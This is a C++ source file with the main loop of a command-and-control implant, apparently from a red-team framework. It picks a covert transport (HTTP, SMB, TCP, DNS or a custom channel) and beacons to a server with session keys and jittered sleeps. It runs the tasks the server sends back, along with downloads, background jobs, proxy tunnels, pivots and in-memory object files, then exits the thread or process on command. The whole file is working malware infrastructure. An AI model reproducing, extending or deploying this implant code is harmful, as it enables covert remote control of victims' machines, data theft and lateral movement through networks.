#include "main.h"
#include "ApiLoader.h"
#include "Commander.h"
#include "utils.h"
#include "WaitMask.h"
#include "Boffer.h"
#include "Connector.h"

#if defined(BEACON_OPENMALLEABLEHTTP)
#include "ConnectorOpenMalleableHTTP.h"
#elif defined(BEACON_OPENMALLEABLESMB)
#include "ConnectorOpenMalleableSMB.h"
#elif defined(BEACON_OPENMALLEABLETCP)
#include "ConnectorOpenMalleableTCP.h"
#elif defined(BEACON_OPENMALLEABLEDNS)
#include "ConnectorOpenMalleableDNS.h"
#elif defined(BEACON_OPENMALLEABLEUDC2)
#include "ConnectorUDC2.h"
#endif

Agent* g_Agent;
Connector* g_Connector;

static Connector* CreateConnector()
{
#if defined(BEACON_OPENMALLEABLEHTTP)
	return new ConnectorOpenMalleableHTTP();
#elif defined(BEACON_OPENMALLEABLESMB)
	return new ConnectorOpenMalleableSMB();
#elif defined(BEACON_OPENMALLEABLETCP)
	return new ConnectorOpenMalleableTCP();
#elif defined(BEACON_OPENMALLEABLEDNS)
	return new ConnectorOpenMalleableDNS();
#elif defined(BEACON_OPENMALLEABLEUDC2)
	return new ConnectorUDC2();
#endif
}

DWORD WINAPI AgentMain(LPVOID lpParam)
{
	if (!ApiLoad())
		return 0;

	g_Agent = new Agent();
	g_Connector = CreateConnector();

	g_AsyncBofManager = new Boffer();
	g_AsyncBofManager->Initialize();

	ULONG beatSize = 0;
	BYTE* beat = g_Agent->BuildBeat(&beatSize);

	if (!g_Connector->SetProfile(&g_Agent->config->profile, beat, beatSize))
		return 0;

	MemFreeLocal((LPVOID*)&beat, beatSize);

	Packer* packerOut = new Packer();
	packerOut->Pack32(0);

	do {
		if (!g_Connector->WaitForConnection())
			continue;

		do {
			if (packerOut->datasize() > 4) {
				packerOut->Set32(0, packerOut->datasize());
				g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
				packerOut->Clear(TRUE);
				packerOut->Pack32(0);
			}
			else {
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
			}

			BOOL hasResponse = (g_Connector->RecvSize() > 0 && g_Connector->RecvData());
			if (g_Agent->HasPendingSessionKey && hasResponse) {
				g_Agent->ApplyPendingSessionKey();
				g_Connector->UpdateSessionKey(g_Agent->SessionKey);
			}

			if (hasResponse)
				g_Agent->commander->ProcessCommandTasks(g_Connector->RecvData(), g_Connector->RecvSize(), packerOut);
			g_Connector->RecvClear();

			g_Agent->downloader->ProcessDownloader(packerOut);
			g_Agent->jober->ProcessJobs(packerOut);
			g_Agent->proxyfire->ProcessTunnels(packerOut);
			g_Agent->pivotter->ProcessPivots(packerOut);
			g_AsyncBofManager->ProcessAsyncBofs(packerOut);

			if (g_Agent->IsActive()) {
				const BOOL hasOutput = (packerOut->datasize() >= 8);
				g_Connector->Sleep(g_AsyncBofManager->GetWakeupEvent(), g_Agent->GetWorkingSleep(), g_Agent->config->sleep_delay, g_Agent->config->jitter_delay, hasOutput);
			}

		} while (g_Connector->IsConnected() && g_Agent->IsActive());

		if (!g_Agent->IsActive() && g_Connector->IsConnected()) {
			g_Agent->commander->Exit(packerOut);
			packerOut->Set32(0, packerOut->datasize());
			g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
			g_Connector->RecvClear();

			for (int flushAttempt = 0; g_Connector->HasPendingOutput() && flushAttempt < 60; flushAttempt++) {
				ApiWin->Sleep(500);
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
				g_Connector->RecvClear();
			}
		}

		g_Connector->Disconnect();

	} while (g_Agent->IsActive());

	packerOut->Clear(FALSE);
	delete packerOut;

	g_Connector->CloseConnector();
	AgentExit(g_Agent->config->exit_method);
	return 0;
}

void AgentExit(const int method)
{
	if (method == 1)
		ApiNt->RtlExitUserThread(STATUS_SUCCESS);
	else if (method == 2)
		ApiNt->RtlExitUserProcess(STATUS_SUCCESS);
}
